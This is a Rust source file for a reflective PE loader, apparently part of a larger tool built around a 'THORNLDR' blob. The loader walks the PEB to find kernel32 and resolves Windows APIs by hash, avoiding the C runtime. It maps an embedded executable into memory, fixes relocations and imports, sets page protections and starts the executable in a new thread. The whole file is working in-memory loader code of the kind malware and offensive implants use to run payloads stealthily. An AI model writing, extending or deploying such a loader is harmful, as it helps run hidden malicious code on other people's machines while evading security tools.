// loader.rs — Reflective PE loader
//
// Called from entry.rs with rcx = blob_base (address of "THORNLDR" header).
//
// Pipeline:
//   1. Parse THORNLDR header → locate embedded PE
//   2. Walk PEB → kernel32 base
//   3. Hash-resolve: VirtualAlloc, VirtualProtect, LoadLibraryA,
//                    GetProcAddress, CreateThread, ExitThread
//   4. VirtualAlloc(SizeOfImage, PAGE_READWRITE)
//   5. Copy PE headers + sections into allocation
//   6. Apply base relocations (DIR64 only)
//   7. Resolve import table via LoadLibraryA + GetProcAddress
//   8. VirtualProtect each section to correct permissions (no section is RWX)
//   9. CreateThread at AddressOfEntryPoint
//  10. ExitThread(0) — loader thread done

use crate::api_hash::{
    get_proc_by_hash,
    FnVirtualAlloc, FnVirtualProtect, FnLoadLibraryA,
    FnGetProcAddress, FnCreateThread, FnExitThread,
    HASH_VIRTUAL_ALLOC, HASH_VIRTUAL_PROTECT, HASH_LOAD_LIBRARY_A,
    HASH_GET_PROC_ADDRESS, HASH_CREATE_THREAD, HASH_EXIT_THREAD,
};
use crate::peb_walk::find_kernel32;

// ── Win32 constants ───────────────────────────────────────────────────────────
const MEM_COMMIT:   u32 = 0x00001000;
const MEM_RESERVE:  u32 = 0x00002000;

const PAGE_NOACCESS:          u32 = 0x01;
const PAGE_READONLY:          u32 = 0x02;
const PAGE_READWRITE:         u32 = 0x04;
const PAGE_EXECUTE:           u32 = 0x10;
const PAGE_EXECUTE_READ:      u32 = 0x20;
const PAGE_EXECUTE_READWRITE: u32 = 0x40;

const SCN_MEM_EXECUTE: u32 = 0x2000_0000;
const SCN_MEM_READ:    u32 = 0x4000_0000;
const SCN_MEM_WRITE:   u32 = 0x8000_0000;

const IMAGE_REL_BASED_DIR64: u16 = 10;

// ── Safe byte copy (avoids any CRT memcpy call) ───────────────────────────────
#[inline(always)]
unsafe fn raw_copy(dst: *mut u8, src: *const u8, count: usize) {
    core::arch::asm!(
        "rep movsb",
        inout("rdi") dst  => _,
        inout("rsi") src  => _,
        inout("rcx") count => _,
        options(nostack),
    );
}

// ── PE header accessors (offset-based, no struct definitions) ─────────────────
//
// All offsets are for PE32+ (x64).  The loader only processes x64 PEs.

#[inline(always)]
unsafe fn pe_nt(pe: *const u8) -> *const u8 {
    let e_lfanew = (pe.add(0x3C) as *const i32).read_unaligned();
    pe.add(e_lfanew as usize)
}

/// OptionalHeader base = NT headers base + 4 (Signature) + 20 (FileHeader)
#[inline(always)]
unsafe fn pe_opt(pe: *const u8) -> *const u8 {
    pe_nt(pe).add(24)
}

#[inline(always)]
unsafe fn pe_num_sections(pe: *const u8) -> u16 {
    // FileHeader.NumberOfSections at NT+4+2 = NT+6
    (pe_nt(pe).add(6) as *const u16).read_unaligned()
}

#[inline(always)]
unsafe fn pe_size_opt_hdr(pe: *const u8) -> u16 {
    // FileHeader.SizeOfOptionalHeader at NT+4+16 = NT+20
    (pe_nt(pe).add(20) as *const u16).read_unaligned()
}

/// Pointer to first IMAGE_SECTION_HEADER (each is 40 bytes).
#[inline(always)]
unsafe fn pe_first_section(pe: *const u8) -> *const u8 {
    pe_nt(pe).add(4 + 20 + pe_size_opt_hdr(pe) as usize)
}

// ── Main loader function ──────────────────────────────────────────────────────

#[no_mangle]
pub unsafe extern "C" fn loader_main(blob_base: *const u8) {
    // ── Step 1: Parse THORNLDR header ─────────────────────────────────────────
    // Header layout: magic[8] | pe_offset u32 | pe_size u32
    let pe_offset = (blob_base.add(8) as *const u32).read_unaligned() as usize;
    let pe        = blob_base.add(pe_offset);

    // Validate MZ magic
    if (pe as *const u16).read_unaligned() != 0x5A4D { return; }

    // ── Step 2: Resolve APIs ──────────────────────────────────────────────────
    let k32 = find_kernel32();
    if k32.is_null() { return; }

    let va  = core::mem::transmute::<_, FnVirtualAlloc  >(get_proc_by_hash(k32, HASH_VIRTUAL_ALLOC));
    let vp  = core::mem::transmute::<_, FnVirtualProtect>(get_proc_by_hash(k32, HASH_VIRTUAL_PROTECT));
    let lla = core::mem::transmute::<_, FnLoadLibraryA  >(get_proc_by_hash(k32, HASH_LOAD_LIBRARY_A));
    let gpa = core::mem::transmute::<_, FnGetProcAddress>(get_proc_by_hash(k32, HASH_GET_PROC_ADDRESS));
    let ct  = core::mem::transmute::<_, FnCreateThread  >(get_proc_by_hash(k32, HASH_CREATE_THREAD));
    let et  = core::mem::transmute::<_, FnExitThread    >(get_proc_by_hash(k32, HASH_EXIT_THREAD));

    // Check all resolved (non-null = cast result non-zero)
    if (va  as usize) == 0 || (vp  as usize) == 0 || (lla as usize) == 0
    || (gpa as usize) == 0 || (ct  as usize) == 0
    { return; }

    // ── Step 3: Parse key PE fields ───────────────────────────────────────────
    let opt               = pe_opt(pe);
    let image_base_pref   = (opt.add(24) as *const u64).read_unaligned();  // ImageBase
    let size_of_image     = (opt.add(56) as *const u32).read_unaligned() as usize; // SizeOfImage
    let size_of_headers   = (opt.add(60) as *const u32).read_unaligned() as usize; // SizeOfHeaders
    let entry_rva         = (opt.add(16) as *const u32).read_unaligned() as usize; // AddressOfEntryPoint
    let num_sections      = pe_num_sections(pe) as usize;
    let first_section     = pe_first_section(pe);

    // ── Step 4: Allocate RW image region ──────────────────────────────────────
    let alloc = va(core::ptr::null_mut(), size_of_image, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if alloc.is_null() { return; }

    // ── Step 5a: Copy PE headers ──────────────────────────────────────────────
    raw_copy(alloc, pe, size_of_headers);

    // ── Step 5b: Copy sections ────────────────────────────────────────────────
    // Each IMAGE_SECTION_HEADER is 40 bytes:
    //   +8  VirtualSize     u32
    //   +12 VirtualAddress  u32
    //   +16 SizeOfRawData   u32
    //   +20 PointerToRawData u32
    let mut i = 0;
    while i < num_sections {
        let sec      = first_section.add(i * 40);
        let virt_va  = (sec.add(12) as *const u32).read_unaligned() as usize;
        let raw_size = (sec.add(16) as *const u32).read_unaligned() as usize;
        let raw_off  = (sec.add(20) as *const u32).read_unaligned() as usize;

        if raw_size > 0 && raw_off > 0 {
            raw_copy(alloc.add(virt_va), pe.add(raw_off), raw_size);
        }
        i += 1;
    }

    // ── Step 6: Apply base relocations ────────────────────────────────────────
    let delta = alloc as i64 - image_base_pref as i64;
    if delta != 0 {
        apply_relocations(alloc, opt, delta);
    }

    // ── Step 7: Resolve imports ───────────────────────────────────────────────
    resolve_imports(alloc, opt, lla, gpa);

    // ── Step 8: Set section permissions ──────────────────────────────────────
    set_section_permissions(alloc, first_section, num_sections, vp);

    // ── Step 9: Spawn PE entry point in a new thread ─────────────────────────
    let oep: unsafe extern "system" fn(*mut u8) -> u32 =
        core::mem::transmute(alloc.add(entry_rva));

    ct(core::ptr::null_mut(), 0, oep, core::ptr::null_mut(), 0, core::ptr::null_mut());

    // ── Step 10: Exit this loader thread cleanly ─────────────────────────────
    if (et as usize) != 0 {
        et(0);
    }
    // Fallback — should not reach here
    loop { core::arch::asm!("pause", options(nostack, nomem)); }
}

// ── Base relocation fixup ─────────────────────────────────────────────────────
unsafe fn apply_relocations(alloc: *mut u8, opt: *const u8, delta: i64) {
    // DataDirectory[5] = Base Relocation Directory
    // DataDirectory starts at OptionalHeader + 112; each entry is 8 bytes.
    let reloc_rva  = (opt.add(112 + 5 * 8)     as *const u32).read_unaligned();
    let reloc_size = (opt.add(112 + 5 * 8 + 4) as *const u32).read_unaligned();

    if reloc_rva == 0 || reloc_size == 0 { return; }

    let mut block     = alloc.add(reloc_rva  as usize);
    let     reloc_end = alloc.add(reloc_rva  as usize + reloc_size as usize);

    while block < reloc_end {
        // IMAGE_BASE_RELOCATION: VirtualAddress u32 | SizeOfBlock u32
        let page_rva   = (block         as *const u32).read_unaligned() as usize;
        let block_size = (block.add(4)  as *const u32).read_unaligned() as usize;
        if block_size < 8 { break; }

        let num_entries = (block_size - 8) / 2;
        let mut j = 0;
        while j < num_entries {
            let entry      = (block.add(8 + j * 2) as *const u16).read_unaligned();
            let reloc_type = entry >> 12;
            let reloc_off  = (entry & 0x0FFF) as usize;

            if reloc_type == IMAGE_REL_BASED_DIR64 {
                let target = alloc.add(page_rva + reloc_off) as *mut i64;
                let val    = target.read_unaligned();
                target.write_unaligned(val.wrapping_add(delta));
            }
            // type 0 = padding, skip
            j += 1;
        }
        block = block.add(block_size);
    }
}

// ── Import resolution ─────────────────────────────────────────────────────────
unsafe fn resolve_imports(
    alloc:  *mut  u8,
    opt:    *const u8,
    lla:    FnLoadLibraryA,
    gpa:    FnGetProcAddress,
) {
    // DataDirectory[1] = Import Directory
    let import_rva = (opt.add(112 + 1 * 8) as *const u32).read_unaligned();
    if import_rva == 0 { return; }

    // Walk IMAGE_IMPORT_DESCRIPTORs (20 bytes each):
    //   +0  OriginalFirstThunk u32  (INT RVA)
    //   +12 Name               u32  (DLL name RVA)
    //   +16 FirstThunk         u32  (IAT RVA)
    let mut desc = alloc.add(import_rva as usize);

    loop {
        let name_rva = (desc.add(12) as *const u32).read_unaligned();
        if name_rva == 0 { break; }  // null-terminator descriptor

        let dll_name = alloc.add(name_rva as usize);
        let hmod     = lla(dll_name);
        // Continue even if LoadLibraryA fails — some API set DLLs may already be loaded.

        let orig_thunk_rva = (desc         as *const u32).read_unaligned();
        let iat_rva        = (desc.add(16) as *const u32).read_unaligned();

        // Prefer INT (OriginalFirstThunk); fall back to IAT if absent.
        let int_rva = if orig_thunk_rva != 0 { orig_thunk_rva } else { iat_rva };

        let mut k = 0usize;
        loop {
            let thunk = (alloc.add(int_rva as usize + k * 8) as *const u64).read_unaligned();
            if thunk == 0 { break; }

            let resolved = if thunk >> 63 != 0 {
                // Import by ordinal: lower 16 bits = ordinal
                let ordinal = (thunk & 0xFFFF) as u16;
                gpa(hmod, ordinal as usize as *const u8)
            } else {
                // Import by name: IMAGE_IMPORT_BY_NAME at thunk-as-RVA
                // Skip 2-byte Hint field, then null-terminated name follows.
                let ibn_rva = (thunk & 0x7FFF_FFFF_FFFF_FFFF) as usize;
                let name    = alloc.add(ibn_rva + 2);  // +2 = skip Hint
                gpa(hmod, name)
            };

            // Write resolved address into IAT slot
            (alloc.add(iat_rva as usize + k * 8) as *mut u64)
                .write_unaligned(resolved as u64);

            k += 1;
        }

        desc = desc.add(20);
    }
}

// ── Per-section protection ────────────────────────────────────────────────────
unsafe fn set_section_permissions(
    alloc:         *mut u8,
    first_section: *const u8,
    num_sections:  usize,
    vp:            FnVirtualProtect,
) {
    let mut i = 0;
    while i < num_sections {
        let sec       = first_section.add(i * 40);
        let virt_size = (sec.add(8)  as *const u32).read_unaligned() as usize;
        let virt_va   = (sec.add(12) as *const u32).read_unaligned() as usize;
        let chars     = (sec.add(36) as *const u32).read_unaligned();

        if virt_size == 0 { i += 1; continue; }

        let exec  = chars & SCN_MEM_EXECUTE != 0;
        let read  = chars & SCN_MEM_READ    != 0;
        let write = chars & SCN_MEM_WRITE   != 0;

        let prot = match (exec, read, write) {
            (true,  true,  true)  => PAGE_EXECUTE_READWRITE,   // shouldn't exist
            (true,  true,  false) => PAGE_EXECUTE_READ,         // .text — most common
            (true,  false, _)     => PAGE_EXECUTE,
            (false, true,  true)  => PAGE_READWRITE,            // .data
            (false, true,  false) => PAGE_READONLY,             // .rdata, .pdata
            _                     => PAGE_NOACCESS,
        };

        let mut old_prot: u32 = 0;
        vp(alloc.add(virt_va), virt_size, prot, &mut old_prot);

        i += 1;
    }
}
